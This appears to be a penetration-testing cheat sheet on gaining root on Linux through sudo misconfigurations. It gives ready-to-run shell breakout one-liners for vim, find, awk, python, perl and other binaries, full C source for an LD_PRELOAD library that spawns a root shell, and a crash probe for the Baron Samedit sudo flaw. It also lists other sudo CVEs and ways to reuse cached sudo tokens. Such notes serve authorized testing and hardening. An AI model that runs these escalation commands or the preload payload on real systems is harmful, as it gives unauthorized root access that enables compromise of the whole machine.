---
title: Sudo rights
description: "The #1 fast win: what the current user may run as root, GTFOBins breakouts, LD_PRELOAD kept through env_keep, sudo CVEs by version, and cached sudo tokens."
status: unverified
origin: privilege-escalation/linux-privesc.md §3, §14
related:
  - linux-privilege-escalation/suid-and-capabilities
  - linux-privilege-escalation/enumeration
sources:
  - gtfobins
---

```bash
sudo -l                                   # what can this user run as root?
sudo -l -l                                # verbose
```
- Any entry → cross-reference **GTFOBins** for the `sudo` breakout.
- `(ALL : ALL) NOPASSWD: /path/bin` → check GTFOBins for `bin`.
- Common breakouts once allowed via sudo:
```bash
sudo vim -c ':!/bin/sh'
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/profile        # then  !/bin/sh
sudo nmap --interactive       # old; then  !sh
sudo env /bin/sh
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh";'
```
- `LD_PRELOAD` / `LD_LIBRARY_PATH` kept via `env_keep`:
```bash
# compile shell.so that spawns setuid shell, then:
sudo LD_PRELOAD=/tmp/shell.so <allowed_binary>
```

## sudo CVEs to check by version

- **CVE-2021-3156 (Baron Samedit)** heap overflow — sudo < 1.9.5p2.
  `sudoedit -s '\' $(python3 -c 'print("A"*1000)')` → segfault = likely vuln.
- **CVE-2019-14287** — `sudo -u#-1 <cmd>` runs as root when Runas allows non-root.
- **CVE-2023-22809 (sudoedit)** — abuse `EDITOR`/`SUDO_EDITOR` to edit arbitrary file.

## LD_PRELOAD / LD_LIBRARY_PATH (sudo env_keep)

```c
// shell.c  ->  gcc -fPIC -shared -o /tmp/shell.so shell.c -nostartfiles
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init(){ unsetenv("LD_PRELOAD"); setuid(0); setgid(0); system("/bin/bash -p"); }
```
```bash
sudo -l                                   # look for  env_keep+=LD_PRELOAD
sudo LD_PRELOAD=/tmp/shell.so <allowed_cmd>
# Missing-library hijack on a SUID binary:
ldd /path/suidbin ; # drop a malicious .so where it searches a writable path
```

## sudo token reuse / caching

```bash
sudo -n true 2>/dev/null && echo "cached sudo token present"   # reuse without password
# If you can ptrace a shell that has a valid token: inject and run sudo (e.g. sudo-inject / nsjail tricks).
```
